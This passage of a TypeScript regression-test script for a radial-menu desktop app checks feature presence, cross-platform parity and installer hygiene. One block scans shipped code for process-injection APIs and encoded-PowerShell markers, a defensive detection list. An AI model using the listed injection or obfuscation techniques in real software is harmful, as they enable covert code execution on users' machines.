  assert.ok(studioSrc.includes("viewBox={`0 0 ${previewSize} ${previewSize}`}"), "Aperçu roue SVG responsive viewBox requis (anti-crop 4 côtés)");
  assert.ok(!studioSrc.includes("k-winbtn--settings") && !studioSrc.includes("k-winbtn--bug"), "Barre de fenêtre en haut à droite épurée (3 contrôles natifs uniquement)");
  assert.ok(studioSrc.includes('className={`k-winbar${isMac ? " k-winbar--mac" : ""}`}') && !studioSrc.includes('wheelBridge.platform !== "darwin"'), "Boutons fenêtre en haut à droite sur toutes les plateformes, macOS compris");
  assert.ok(!studioSrc.includes('"pt-8"'), "Plus d'espace réservé aux feux tricolores macOS");
  assert.ok(studioSrc.includes("deleteAllNonGlobalProfiles"), "Bouton suppression complète des profils par logiciel requis");
  assert.ok(studioSrc.includes("setBugModalOpen(true)") && studioSrc.includes('topbar.reportBug'), "Bouton Signaler un bug discret en haut à droite de Paramètres requis");
  assert.ok(studioSrc.includes("deletedProfileIds"), "Suppression persistante des profils requise (deletedProfileIds)");
  assert.ok(!studioSrc.includes("Historique des nouveautés installées"), "Le changelog encombrant doit être retiré de Paramètres");
  assert.ok(!studioSrc.includes("kaona_cloud") && !studioSrc.includes("Kaona ID Cloud"), "Plus de rubrique ni de bouton Kaona ID Cloud dans Wheel");

  const overlaySrc = fs.readFileSync(path.join(root, "src", "components", "RadialOverlayWindow.tsx"), "utf8");
  assert.ok(
    overlaySrc.includes("computeAndApplyHit(nextSession, 0, 0, null, null, null)"),
    "L'origine initiale du Thumb Button doit toujours démarrer à (0, 0) au centre de la roue (même en bas d'écran)"
  );
  assert.ok(
    !overlaySrc.includes("cursor.x - session.centerX"),
    "Interdiction d'utiliser cursor - centerX (provoque la sélection de la tranche basse quand la roue est clampée en bas d'écran)"
  );
  assert.ok(
    overlaySrc.includes('"overlay:wheelClick"'),
    "Le clic gauche en mode maintenu (overlay:wheelClick) doit être pris en charge dans RadialOverlayWindow"
  );
  assert.ok(
    overlaySrc.includes("overlay:dragFilesDetected") && overlaySrc.includes("getPathsForDroppedFiles"),
    "Drop2Wheel (overlay:dragFilesDetected + getPathsForDroppedFiles) requis dans RadialOverlayWindow"
  );
  assert.ok(
    overlaySrc.includes("overlay:selectionDetected") && overlaySrc.includes("magicRingActive"),
    "Anneau Magique Contextuel à la sélection requis dans RadialOverlayWindow"
  );
  assert.ok(
    overlaySrc.includes("thumbnailDataUrl") && !overlaySrc.includes("shortProfileLabel"),
    "Pochette d'album estompée requise et mention 'Global' retirée du Hub Central dans RadialOverlayWindow"
  );
  // Regression guard against React hook-order crash (Rendered more hooks than during the previous render)
  const firstEarlyReturnIdx = overlaySrc.indexOf("if (activeBuiltinTool)");
  assert.ok(firstEarlyReturnIdx > 0, "Point de retour conditionnel if (activeBuiltinTool) attendu dans RadialOverlayWindow");
  const afterEarlyReturns = overlaySrc.slice(firstEarlyReturnIdx);
  assert.ok(
    !/\b(useState|useEffect|useMemo|useCallback|useRef)\s*\(/.test(afterEarlyReturns),
    "INTERDICTION STRICTE d'appeler un Hook React après un return conditionnel dans RadialOverlayWindow.tsx"
  );

  assert.ok(
    studioSrc.includes("excludedExes") &&
      studioSrc.includes("undoConfigChange") &&
      studioSrc.includes("downloadAndInstallUpdate"),
    "Blacklist d'apps exclues, Undo/Redo Ctrl+Z et installation OTA 1-clic requis dans StudioDashboard"
  );
  assert.ok(
    overlaySrc.includes("captureActiveSelection"),
    "Capture à la demande de la sélection active (Tab / Sparkles) requise dans RadialOverlayWindow"
  );

  const hookCsSrc = fs.readFileSync(path.join(root, "native", "wheel-hook.cs"), "utf8");
  assert.ok(
    hookCsSrc.includes("SelectBestSmtcSession") &&
      hookCsSrc.includes("_pinnedMediaSourceApp") &&
      hookCsSrc.includes("TriggerMediaActionAndFollow") &&
      hookCsSrc.includes("thumbnailDataUrl") &&
      hookCsSrc.includes("_excludedExes") &&
      hookCsSrc.includes('"copy_from_target"'),
    "Suivi SMTC épinglé, pochette miniature, _excludedExes et copy_from_target requis dans wheel-hook.cs"
  );
  assert.ok(
    hookCsSrc.includes("HandleTriggerDownFromHook") &&
      hookCsSrc.includes("SafetyAndClipboardLoop") &&
      hookCsSrc.includes("IsInteractiveUserDesktopActive") &&
      !hookCsSrc.includes("IsTriggerPhysicallyDown") &&
      hookCsSrc.includes("WatchParentProcessExit") &&
      !hookCsSrc.includes("Console.InputEncoding"),
    "Ordre FIFO trigger_down, maintien longue durée sans GetAsyncKeyState sur touche interceptée, --parent-pid et compatibilité /target:winexe requis dans wheel-hook.cs"
  );

  // Verify macOS (Swift) & Ubuntu/Linux (Python) Cross-Platform Parity v2.3.0
  const hookMacSrc = fs.readFileSync(path.join(root, "native", "wheel-hook-macos.swift"), "utf8");
  for (const token of [
    "--parent-pid",
    "clipboard_changed",
    "excludedExes",
    "copy_from_target",
    "thumbnailDataUrl",
    "list_open_windows",
    "pick_color",
    "drag_files_detected",
    "wheel_click",
  ]) {
    assert.ok(hookMacSrc.includes(token), `Parité macOS manquante dans wheel-hook-macos.swift : ${token}`);
  }

  const hookLinuxSrc = fs.readFileSync(path.join(root, "native", "wheel-hook-linux.py"), "utf8");
  for (const token of [
    "--parent-pid",
    "clipboard_changed",
    "excludedExes",
    "copy_from_target",
    "thumbnailDataUrl",
    "list_open_windows",
    "pick_color",
    "list_audio_sessions",
    "wheel_click",
  ]) {
    assert.ok(hookLinuxSrc.includes(token), `Parité Ubuntu/Linux manquante dans wheel-hook-linux.py : ${token}`);
  }

  const buildMacSh = fs.readFileSync(path.join(root, "scripts", "build-macos-app.sh"), "utf8");
  const buildLinSh = fs.readFileSync(path.join(root, "scripts", "build-linux-deb.sh"), "utf8");
  assert.ok(buildMacSh.includes("cp -R electron dist build"), "build-macos-app.sh doit embarquer build/icon.png");
  assert.ok(buildLinSh.includes("cp -R electron dist build"), "build-linux-deb.sh doit embarquer build/icon.png");

  const buildNativeSrc = fs.readFileSync(path.join(root, "scripts", "build-native.mjs"), "utf8");
  assert.ok(
    buildNativeSrc.includes('"/target:winexe"') && !buildNativeSrc.includes("ENABLE_UIA"),
    "Compilation /target:winexe (zéro conhost.exe) et retrait UIA requis dans build-native.mjs"
  );

  const buildWinSrc = fs.readFileSync(path.join(root, "scripts", "build-windows-installer.mjs"), "utf8");
  assert.ok(
    !buildWinSrc.includes("Menu Radial, Gestes MX Master 3"),
    "FileDescription épuré strictement à 'Kaona Wheel' requis dans build-windows-installer.mjs"
  );

  // Windows installer and first-boot hygiene (R1-R4).
  {
    const nsi = buildWinSrc.slice(buildWinSrc.indexOf("const nsiContent = `"), buildWinSrc.indexOf("fs.writeFileSync(nsiScriptPath"));
    assert.ok(nsi.length > 1000, "Script NSIS trouvé dans build-windows-installer.mjs");
    // R1: the installer never writes a Run key (it only removes them on uninstall).
    assert.ok(!/WriteReg\w+\s+HK\w+\s+"[^"]*CurrentVersion\\\\+Run"/.test(nsi), "R1 : aucune clé Run écrite par l'installeur");
    assert.ok(!/\\Startup\b|\$SMSTARTUP/i.test(nsi), "R1 : aucun raccourci dans le dossier Démarrage");
    const defaults = require(path.join(root, "electron", "default-config.cjs"));
    const defaultSettings = (defaults.DEFAULT_CONFIG || defaults.defaultConfig || defaults).settings;
    assert.equal(defaultSettings.launchAtStartup, false, "R1 : lancement au démarrage décoché par défaut");
    const mainForRun = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    const loginCalls = mainForRun.split("app.setLoginItemSettings(").length - 1;
    const setFn = mainForRun.slice(mainForRun.indexOf("function setLaunchAtStartup("), mainForRun.indexOf("function setLaunchAtStartup(") + 3000);
    assert.ok(loginCalls === 1 && setFn.includes("app.setLoginItemSettings("), "R1 : la clé Run n'est écrite que par setLaunchAtStartup (choix de l'utilisateur)");
    const bootBlock = mainForRun.slice(mainForRun.indexOf("app.whenReady().then("));
    assert.ok(!bootBlock.slice(0, bootBlock.indexOf("\n});")).includes("setLaunchAtStartup("), "R1 : rien n'active le démarrage auto au lancement");
    // R2: "Run Kaona Wheel" unchecked on a first install, nothing launched in /S.
    assert.ok(
      nsi.includes('ReadRegStr $IsUpdate HKCU "Software\\\\Kaona Wheel" "Install_Dir"') &&
        nsi.includes("!define MUI_PAGE_CUSTOMFUNCTION_SHOW FinishShow") &&
        nsi.indexOf("MUI_PAGE_CUSTOMFUNCTION_SHOW FinishShow") < nsi.indexOf("!insertmacro MUI_PAGE_FINISH") &&
        /Function FinishShow\s+StrCmp \$IsUpdate "" 0 \+2\s+SendMessage \$mui\.FinishPage\.Run 0x00F1 0 0/.test(nsi),
      "R2 : case « Lancer » décochée à la première installation"
    );
    assert.ok(!/\bExec(Shell|Wait)?\s/.test(nsi), "R2 : l'installeur ne lance aucun programme");
    // Clean stop, the setup kills no process and drops no nsExec.dll.
    assert.ok(!/taskkill|tskill|nsExec::|nsProcess|System::Call/i.test(nsi), "§3.3 : aucun taskkill ni plugin de processus dans l'installeur");
    assert.ok(!/MUI_LANGDLL_DISPLAY|LangDLL/i.test(nsi.replace(/;[^\n\r]*/g, "")), "Installeur sans fenêtre de langue : aucun LangDLL.dll déposé dans %TEMP%");
    assert.equal((nsi.match(/^\s*!insertmacro WaitAppClosed\s*$/gm) || []).length, 2, "§3.3 : arrêt propre à l'installation et à la désinstallation");
    assert.ok(nsi.indexOf("\n  !insertmacro WaitAppClosed") < nsi.indexOf('SetOutPath "$INSTDIR"'), "§3.3 : attente avant d'écrire les fichiers");
    assert.ok(/IfSilent wac_giveup/.test(nsi) && /SetErrorLevel 2\s+Abort/.test(nsi), "§3.3 : en mode silencieux, abandon au lieu d'une boucle sans fin");
    assert.ok(mainForRun.includes("watchInstallerQuitRequest({ dataDir: getDataDir(), onQuit: () => app.quit() })"), "§3.3 : l'appli écoute la demande d'arrêt de l'installeur");
    // R4: no process injection or encoded PowerShell anywhere in the shipped code.
    const shipped = [
      hookCsSrc,
      fs.readFileSync(path.join(root, "native", "wheel-hook-macos.swift"), "utf8"),
      fs.readFileSync(path.join(root, "native", "wheel-hook-linux.py"), "utf8"),
      ...fs.readdirSync(path.join(root, "electron"), { recursive: true })
        .map(String)
        .filter((f) => /\.(c?js|mjs)$/.test(f))
        .map((f) => fs.readFileSync(path.join(root, "electron", f), "utf8")),
    ].join("\n");
    for (const bad of ["WriteProcessMemory", "CreateRemoteThread", "VirtualAllocEx", "NtWriteVirtualMemory", "QueueUserAPC", "SetThreadContext", "LoadLibrary", "-EncodedCommand", "-encodedcommand", "FromBase64String"]) {
      assert.ok(!shipped.includes(bad), `R4 : ${bad} absent du code livré`);
    }
    // Only low-level hooks (no DLL injected into other processes), and OpenProcess read-only.
    assert.ok(!/SetWindowsHookEx\((?!WH_MOUSE_LL|WH_KEYBOARD_LL|int idHook)/.test(hookCsSrc), "R4 : seuls les hooks bas niveau WH_MOUSE_LL / WH_KEYBOARD_LL");
    for (const m of hookCsSrc.matchAll(/OpenProcess\(([^,]+),/g)) {
      assert.ok(/SYNCHRONIZE|PROCESS_QUERY_LIMITED_INFORMATION|uint dwDesiredAccess/.test(m[1]), "R4 : OpenProcess en lecture seule : " + m[1]);
    }
    // no UDP / LAN discovery in Wheel; the LAN share server starts only on demand.
    assert.ok(!/require\(["']node:dgram["']\)|require\(["']dgram["']\)|53318/.test(shipped), "aucun trafic UDP ni port 53318");
    assert.ok(!bootBlock.slice(0, bootBlock.indexOf("\n});")).includes("ensureLanShareServer"), "partage LAN jamais démarré au lancement");
    logPass("Installeur Windows (0 clé Run, « Lancer » décoché à la 1re installation, rien en /S), 0 injection ni PowerShell encodé, 0 UDP");
  }

  // Security & process consolidation checks in electron/main.cjs
  const mainCjsSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
  const updaterCjsSrc = fs.readFileSync(path.join(root, "electron", "updater.cjs"), "utf8");
  assert.ok(
    mainCjsSrc.includes("SERVICES.bugReportEndpoint") && !/https?:\/\/[a-z0-9.-]+\.[a-z]{2,}\/api\//i.test(mainCjsSrc),
    "Le relais centralisé vient de la configuration des services, sans adresse en dur"
  );
  assert.ok(
    mainCjsSrc.includes('process.platform === "win32"') &&
      // GPU and network services must stay in their own sandboxed processes
      !mainCjsSrc.includes('"in-process-gpu"') &&
      !mainCjsSrc.includes('"enable-features", "NetworkServiceInProcess2"') &&
      !mainCjsSrc.includes('appendSwitch("disable-site-isolation-trials")') &&
      mainCjsSrc.includes('"renderer-process-limit", "1"') &&
      mainCjsSrc.includes('"--parent-pid"') &&
      mainCjsSrc.includes("clipboard_changed") &&
      mainCjsSrc.includes("CROSS_PLATFORM_EXE_GROUPS") &&
      mainCjsSrc.includes("terminalChildCache") &&
      mainCjsSrc.includes("selection:captureActive") &&
      updaterCjsSrc.includes("system:downloadAndInstallUpdate"),
    "Consolidation processus Win32, parité multi-OS (CROSS_PLATFORM_EXE_GROUPS), cache terminal, capture sélection et OTA requis dans electron/main.cjs"
  );
    assert.ok(
      !mainCjsSrc.includes("discord.com/api/webhooks") &&
        !studioSrc.includes("discord.com/api/webhooks"),
      "Aucune URL brute de webhook Discord ne doit figurer dans le code client ou Electron"
    );

    // v2.4.0 Deliverables Verification (Floating Drop Shelf, Onboarding & OS Permissions, Dual Trigger, Clipboard Privacy & Lossless PNG, Open Window Picker, Single-Profile Export/Import)
    const shelfSrc = fs.readFileSync(path.join(root, "src", "components", "FloatingDropShelf.tsx"), "utf8");
    const onboardingSrc = fs.readFileSync(path.join(root, "src", "components", "OnboardingModal.tsx"), "utf8");
    const toolsSrc = fs.readFileSync(path.join(root, "src", "components", "MiniToolsModal.tsx"), "utf8");
    for (const [name, content] of [
      ["FloatingDropShelf.tsx", shelfSrc],
      ["OnboardingModal.tsx", onboardingSrc],
      ["StudioDashboard.tsx", studioSrc],
      ["MiniToolsModal.tsx", toolsSrc],
    ] as const) {
      assert.ok(!emojiRegex.test(content), `Aucun émoji autorisé dans ${name}`);
    }
    assert.ok(
      shelfSrc.includes("startShelfNativeDrag") &&
        shelfSrc.includes("setShelfCollapsed") &&
        onboardingSrc.includes("checkOsPermissions") &&
        onboardingSrc.includes("requestOsPermission") &&
        studioSrc.includes("openVisualWindowPicker") &&
        studioSrc.includes("exportSingleProfile") &&
        studioSrc.includes("importSingleProfile"),
      "FloatingDropShelf, OnboardingModal, OpenWindowPicker et Single-Profile Export/Import requis"
    );
    // IPC handlers live in main.cjs and, by domain, in electron/ipc/ (D.6+).
    const ipcDir = path.join(root, "electron", "ipc");
    const mainAndIpcSrc = [mainCjsSrc, ...fs.readdirSync(ipcDir).filter((f) => f.endsWith(".cjs")).map((f) => fs.readFileSync(path.join(ipcDir, f), "utf8"))].join("\n");
    for (const token of [
      "shelf:startDrag",
      "system:checkPermissions",
      "window:listOpen",
      "profile:exportSingle",
      "profile:importSingle",
      "hasConfidentialElectronFormats",
      "clipboard-images",
      "kaona-wheel-profile-v1",
    ]) {
      assert.ok(mainAndIpcSrc.includes(token), `Jeton v2.4.0 manquant dans electron/main.cjs ou electron/ipc/ : ${token}`);
    }
    assert.ok(
      hookCsSrc.includes("ExcludeClipboardContentFromMonitorProcessing") &&
        hookCsSrc.includes("_secondaryKind") &&
        hookMacSrc.includes("ConcealedType") &&
        hookMacSrc.includes("check_permissions") &&
        hookLinuxSrc.includes("x-kde-passwordmanagerhint") &&
        hookLinuxSrc.includes("check_permissions"),
      "Parité v2.4.0 (Confidential Clipboard + Dual Trigger + check_permissions) requise sur Windows, macOS & Ubuntu"
    );

    // v2.5.0 Deliverables Verification:
    // 1) Drag-and-Drop Reordering & Live In-Place Editing
    // 2) True Multi-Level Sub-Wheels / Folders (sub_wheel)
    // 3) Per-Application Mouse Button Remapping (Mouse4 / Mouse5 / MiddleClick)
    // 4) Right-Click Cancel Fix During Hold & Glide (wheel_cancel + swallowNextRightUp)
    // 5) Full macOS & Ubuntu Native Daemon Parity (CoreAudio, DisplayServices, Macro Record/Playback, Capture Trigger, SQLite, Sunset, Topmost/Opacity)
    // 6) Complete 15-Language Localization Across All Panels (i18nPanels.ts)
    const sliceEditorSrc = fs.readFileSync(path.join(root, "src", "components", "SliceActionEditor.tsx"), "utf8");
    const macroTabSrc = fs.readFileSync(path.join(root, "src", "components", "MacroStudioTab.tsx"), "utf8");
    const wheelSkinsSrc = fs.readFileSync(path.join(root, "src", "core", "wheelSkins.tsx"), "utf8");
    const i18nPanelsSrc = fs.readFileSync(path.join(root, "src", "core", "i18nPanels.ts"), "utf8");
    const kaonaSyncSrc = fs.readFileSync(path.join(root, "electron", "kaona-sync.cjs"), "utf8");

    for (const [name, content] of [
      ["SliceActionEditor.tsx", sliceEditorSrc],
      ["MacroStudioTab.tsx", macroTabSrc],
      ["RadialOverlayWindow.tsx", overlaySrc],
      ["wheelSkins.tsx", wheelSkinsSrc],
      ["i18nPanels.ts", i18nPanelsSrc],
    ] as const) {
      assert.ok(!emojiRegex.test(content), `Aucun émoji autorisé dans ${name}`);
    }

    // Sub-wheel action catalog & metadata inference
    assert.ok(
      ACTION_CATEGORIES.some((c) => c.id === "sub_wheel"),
      "Catégorie 'sub_wheel' requise dans ACTION_CATEGORIES"
    );
    const subWheelMeta = inferSliceMetadata({ type: "sub_wheel", slices: [] });
    assert.equal(subWheelMeta.icon, "FolderOpen");
    const passthroughMeta = inferSliceMetadata({ type: "system_passthrough" });
    assert.equal(passthroughMeta.icon, "MousePointer");

    // Drag-and-Drop & Direct Wheel Editing + Sub-Wheels
    assert.ok(
      wheelSkinsSrc.includes("dragSourceIdx") &&
        wheelSkinsSrc.includes("dragTargetIdx") &&
        wheelSkinsSrc.includes("onSliceContextMenu") &&
        wheelSkinsSrc.includes("onSlicePointerDown") &&
        wheelSkinsSrc.includes("onSlicePointerUp") &&
        wheelSkinsSrc.includes('slice.action.type === "sub_wheel"'),
      "Drag-and-drop SVG & badge dossier sub_wheel requis dans wheelSkins.tsx"
    );
    assert.ok(
      overlaySrc.includes("wheelEditMode") &&
        overlaySrc.includes("swapLiveSlices") &&
        overlaySrc.includes("quickEditTarget") &&
        overlaySrc.includes("openStudioAtSlice") &&
        overlaySrc.includes("subWheelStack") &&
        overlaySrc.includes("enterSubWheel") &&
        overlaySrc.includes("popSubWheel"),
      "Mode édition directe sur la roue, glisser-déposer live et sous-roues requis dans RadialOverlayWindow.tsx"
    );
    assert.ok(
      studioSrc.includes("swapSvgRingSlices") &&
        studioSrc.includes("studio:focusSlice") &&
        studioSrc.includes("subWheelPath") &&
        studioSrc.includes("renderMouseButtonsRemapper") &&
        sliceEditorSrc.includes("buildPresetFolderSlices") &&
        sliceEditorSrc.includes("onOpenSubWheel"),
      "Glisser-déposer SVG Studio, navigation fil d'Ariane sous-roues et remappage boutons souris requis dans StudioDashboard & SliceActionEditor"
    );

    // Per-App Mouse Button Remapping + Right-Click Cancel Fix across Main, Cloud Sync & All 3 OS Daemons
    assert.ok(
      mainCjsSrc.includes("buildDaemonButtonRemaps") &&
        mainCjsSrc.includes("resolveEffectiveMouseButtonAction") &&
        mainCjsSrc.includes('"mouse_button_remap"') &&
        mainCjsSrc.includes("studio:openSliceEditor") &&
        mainCjsSrc.includes("studio:focusSlice") &&
        kaonaSyncSrc.includes("mouseButtons"),
      "Remappage boutons souris par logiciel, ouverture directe de tranche Studio et sync Cloud mouseButtons requis"
    );
    assert.ok(
      hookCsSrc.includes("ShouldRemapMouseButton") &&
        hookCsSrc.includes('"mouse_button_remap"') &&
        hookCsSrc.includes('"wheel_cancel"') &&
        hookCsSrc.includes("_swallowNextRightUp") &&
        hookMacSrc.includes("shouldRemapMouseButton") &&
        hookMacSrc.includes('"mouse_button_remap"') &&
        hookMacSrc.includes('"wheel_cancel"') &&
        hookMacSrc.includes("swallowNextRightUp") &&
        hookLinuxSrc.includes("should_remap_mouse_button") &&
        hookLinuxSrc.includes('"mouse_button_remap"') &&
        hookLinuxSrc.includes('"wheel_cancel"'),
      "Remappage Mouse4/Mouse5/MiddleClick et annulation au clic droit pendant maintien requis sur Windows, macOS et Ubuntu"
    );

    // Full macOS & Ubuntu Native Daemon Parity v2.5.0
    for (const token of [
      "import CoreAudio",
      "capture_trigger_start",
      "record_start",
      "run_macro",
      "emit_bind_key",
      "read_sqlite_query",
      "sunset_action",
      "list_audio_devices",
      "set_audio_device",
      "DisplayServices",
    ]) {
      assert.ok(hookMacSrc.includes(token), `Parité macOS v2.5.0 manquante dans wheel-hook-macos.swift : ${token}`);
    }
    for (const token of [
      "capture_trigger_start",
      "record_start",
      "run_macro",
      "emit_bind_key",
      "read_sqlite_query",
      "sunset_action",
      "toggle_topmost",
      "toggle_window_opacity",
      "toggle_keep_awake",
    ]) {
      assert.ok(hookLinuxSrc.includes(token), `Parité Ubuntu/Linux v2.5.0 manquante dans wheel-hook-linux.py : ${token}`);
    }

    // Strict Cross-Platform Protocol & Packaging Parity (Windows / macOS / Ubuntu)
    for (const lfFile of ["scripts/build-macos-app.sh", "scripts/build-linux-deb.sh", "native/wheel-hook-linux.py"]) {
      const rawContent = fs.readFileSync(path.join(root, lfFile), "utf8");
      assert.ok(!rawContent.includes("\r\n"), `Fins de ligne LF (\\n) obligatoires pour shebang Unix : ${lfFile}`);
    }
    for (const remapKey of ["remapButtons", "passthroughButtons", "matchExes", "matchChildExes", "matchTitles", "isManualOverride"]) {
      assert.ok(mainCjsSrc.includes(remapKey), `Clé buttonRemaps manquante dans electron/main.cjs : ${remapKey}`);
      assert.ok(hookCsSrc.includes(`"${remapKey}"`), `Clé buttonRemaps manquante dans wheel-hook.cs : ${remapKey}`);
      assert.ok(hookMacSrc.includes(`"${remapKey}"`), `Clé buttonRemaps manquante dans wheel-hook-macos.swift : ${remapKey}`);
      assert.ok(hookLinuxSrc.includes(`"${remapKey}"`), `Clé buttonRemaps manquante dans wheel-hook-linux.py : ${remapKey}`);
    }
    assert.ok(
      hookMacSrc.includes('evPayload["count"]') && hookLinuxSrc.includes('ev_payload["count"]'),
      "Le compteur live record_step.count doit être émis sur macOS et Ubuntu"
    );
    assert.ok(
      hookMacSrc.includes('mode == "next_monitor"') &&
        hookMacSrc.includes('mode == "minimize"') &&
        hookMacSrc.includes('case "maximize"') &&
        hookMacSrc.includes('case "toggle_topmost"') &&
        hookMacSrc.includes('case "toggle_window_opacity"') &&
        !hookMacSrc.includes("NSEvent.mouseLocation"),
      "Snap multi-écrans/maximize/minimize, commandes fenêtre et coordonnées Quartz pick_color requis sur macOS"
    );
    assert.ok(
      hookLinuxSrc.includes('mode == "next_monitor"') &&
        hookLinuxSrc.includes('mode == "minimize"') &&
        hookLinuxSrc.includes('mode == "maximize"') &&
        hookLinuxSrc.includes("XdndSelection"),
      "Snap multi-écrans/maximize/minimize et détection de glisser-déposer XdndSelection requis sur Ubuntu"
    );
    const integrationsSrc = fs.readFileSync(path.join(root, "electron", "integrations-engine.cjs"), "utf8");
    const logiImporterSrc = fs.readFileSync(path.join(root, "electron", "logi-importer.cjs"), "utf8");
    assert.ok(
      mainCjsSrc.includes("spawnCrossPlatformApp") &&
        mainCjsSrc.includes("kaona-wheel.desktop") &&
        !mainCjsSrc.includes('titleBarStyle: "hidden"') &&
        integrationsSrc.includes("spawnPlatformBinary") &&
        logiImporterSrc.includes("Application Support"),
      "Support lancement .app macOS, autostart .desktop Ubuntu, barre de fenêtre unifiée et chemins BDD multi-OS requis"
    );
    execFileSync("python", ["-m", "py_compile", path.join(root, "native", "wheel-hook-linux.py")], {
      cwd: root,
      stdio: "inherit",
    });
    logPass("Parité stricte macOS & Ubuntu (protocole JSON-lines, buttonRemaps, Drop2Wheel, multi-moniteurs, autostart & syntaxe Python) validée");

    // Parity (parite.json, Wheel rows "DPI / mouse speed" and "Bluetooth audio"): the three
    // daemons answer get_mouse_speed and describe_bluetooth_outputs with the same events.
    {
      for (const [name, src] of [["wheel-hook.cs", hookCsSrc], ["wheel-hook-macos.swift", hookMacSrc], ["wheel-hook-linux.py", hookLinuxSrc]] as const) {
        assert.ok(/["']get_mouse_speed["']/.test(src) && /["']mouse_speed_state["']/.test(src), `get_mouse_speed répond mouse_speed_state (${name})`);
        assert.ok(/["']describe_bluetooth_outputs["']/.test(src) && /["']bluetooth_outputs["']/.test(src), `describe_bluetooth_outputs répond bluetooth_outputs (${name})`);
      }
      const mac = hookMacSrc.replace(/\r\n/g, "\n");
      // macOS: preference first (what set_mouse_speed writes), IOKit next; inverse of set's formula.
      assert.ok(mac.includes("import IOKit") && mac.includes('CFPreferencesCopyValue("com.apple.mouse.scaling" as CFString') && mac.includes('IOServiceMatching("IOHIDSystem")') && mac.includes('"HIDMouseAcceleration"'), "macOS : vitesse lue dans les préférences puis par IOKit");
      assert.ok(mac.includes("let macScaling = max(0.25, min(5.0, Double(speed) / 10.0 * 1.5))") && mac.includes("Int((scaling / 1.5 * 10.0).rounded())"), "macOS : lecture = inverse exact de set_mouse_speed");
      const macGet = mac.slice(mac.indexOf('case "get_mouse_speed":'), mac.indexOf('case "rehook":'));
      assert.ok(macGet.includes('"ev": "mouse_speed_state"') && macGet.includes('"reqId": reqId') && macGet.includes('"speed": macPointerScalingToSpeed(reading.scaling)') && macGet.includes('"ok": false, "speed": 10'), "macOS : même réponse que Windows");
      // macOS Bluetooth: transport type, Windows states, unplugged from System Information, former fallback kept.
      assert.ok(mac.includes("kAudioDeviceTransportTypeBluetooth") && mac.includes("kAudioDeviceTransportTypeBluetoothLE") && mac.includes('"/usr/sbin/system_profiler"'), "macOS : sortie Bluetooth par type de transport, appairés déconnectés par system_profiler");
      assert.ok(mac.includes('"connected": isBt ? true : isDefault') && mac.includes('"isBluetooth": audioDeviceIsBluetooth(devId)'), "macOS : sorties Bluetooth connectées, repli inchangé pour les autres");
      assert.ok(!/import IOBluetooth|IOBluetoothDevice/.test(mac), "macOS : pas d'IOBluetooth (demanderait l'autorisation Bluetooth)");
      for (const script of ["build-native.mjs", "build-macos-app.sh"]) {
        assert.ok(/IOKit/.test(fs.readFileSync(path.join(root, "scripts", script), "utf8")), `macOS : IOKit lié (${script})`);
      }
      // Linux: pure helpers tested with fake pactl / bluetoothctl / gsettings / xinput outputs.
      assert.equal(
        execFileSync("python", ["-I", path.join(root, "scripts", "check-linux-parity.py"), path.join(root, "native", "wheel-hook-linux.py")], { encoding: "utf8" }).trim(),
        "ok",
        "Linux : vitesse souris (gsettings / xinput selon la session) et état des sorties Bluetooth (pactl / bluetoothctl)"
      );
      logPass("Parité macOS & Linux : get_mouse_speed (préférences + IOKit, gsettings / xinput selon la session) et describe_bluetooth_outputs (CoreAudio + system_profiler, pactl + bluetoothctl), réponses identiques à Windows, replis conservés");
    }

    // Complete 15-Language Localization across all UI panels
    for (const [panelName, panelContent] of [
      ["FloatingDropShelf.tsx", shelfSrc],
      ["OnboardingModal.tsx", onboardingSrc],
      ["MacroStudioTab.tsx", macroTabSrc],
      ["SliceActionEditor.tsx", sliceEditorSrc],
      ["StudioDashboard.tsx", studioSrc],
      ["RadialOverlayWindow.tsx", overlaySrc],
      ["MiniToolsModal.tsx", toolsSrc],
    ] as const) {
      assert.ok(
        panelContent.includes("../core/i18nPanels"),
        `Localisation 15 langues (i18nPanels) requise dans ${panelName}`
      );
    }
    for (const loc of SUPPORTED_LOCALES) {
      assert.ok(tp(loc, "wheel.editModeBtn").length > 0, `tp(wheel.editModeBtn) vide pour ${loc}`);
      assert.ok(tp(loc, "mouseRemap.title").length > 0, `tp(mouseRemap.title) vide pour ${loc}`);
      assert.ok(tp(loc, "shelf.title").length > 0, `tp(shelf.title) vide pour ${loc}`);
      assert.ok(getSkinLabel(loc, "kaona_glass").length > 0, `getSkinLabel vide pour ${loc}`);
      assert.ok(getRingModeLabel(loc, "paged_single").length > 0, `getRingModeLabel vide pour ${loc}`);
      assert.ok(getProfileModeText(loc, "globalOnlyTitle").length > 0, `getProfileModeText(globalOnlyTitle) vide pour ${loc}`);
      assert.ok(getProfileModeText(loc, "perAppTitle").length > 0, `getProfileModeText(perAppTitle) vide pour ${loc}`);
      assert.ok(getDpiModeText(loc, "title").length > 0, `getDpiModeText(title) vide pour ${loc}`);
    }

    // Overlay window options live in electron/window-options.cjs (D.5).
    const overlayOptsSrc = fs.readFileSync(path.join(root, "electron", "window-options.cjs"), "utf8");
    // v2.5.5 Multi-Monitor WS_POPUP Overlay Integrity, Self-Healing Modifiers, Mouse DPI Modes & Global-Everywhere Profile Mode Verification
    assert.ok(
      mainCjsSrc.includes("ensureOverlayWindowOnDisplay") &&
        mainCjsSrc.includes("getLiveCursorDipPoint") &&
        overlayOptsSrc.includes("resizable: false") &&
        overlayOptsSrc.includes("movable: false") &&
        overlayOptsSrc.includes("enableLargerThanScreen: true") &&
        mainCjsSrc.includes("immediateHide") &&
        mainCjsSrc.includes("applyMouseDpiPreset") &&
        mainCjsSrc.includes("display-metrics-changed") &&
        mainCjsSrc.includes("!currentConfig.settings.appProfilesEnabled") &&
        hookCsSrc.includes("!stateChanged") &&
        hookCsSrc.includes("VK_MEDIA_PLAY_PAUSE") &&
        hookCsSrc.includes("SyncModifiersFromAsyncState") &&
        hookCsSrc.includes("set_mouse_speed") &&
        hookMacSrc.includes("set_mouse_speed") &&
        hookLinuxSrc.includes("set_mouse_speed") &&
        studioSrc.includes("getProfileModeText") &&
        studioSrc.includes("getDpiModeText") &&
        kaonaSyncSrc.includes("appProfilesEnabled"),
      "Placement multi-écrans mixed-DPI, auto-cicatrisation des modificateurs, modes DPI multi-OS (set_mouse_speed) et mode 'Même roue partout' requis"
    );

  const css = ["index.css", "studio-shell.css", "studio-light.css", "studio-round.css"].map((f) => fs.readFileSync(path.join(root, "src", f), "utf8")).join("\n");
  for (const theme of ["glass", "amber", "oled", "violet", "emerald", "rose", "cobalt", "frost"]) {
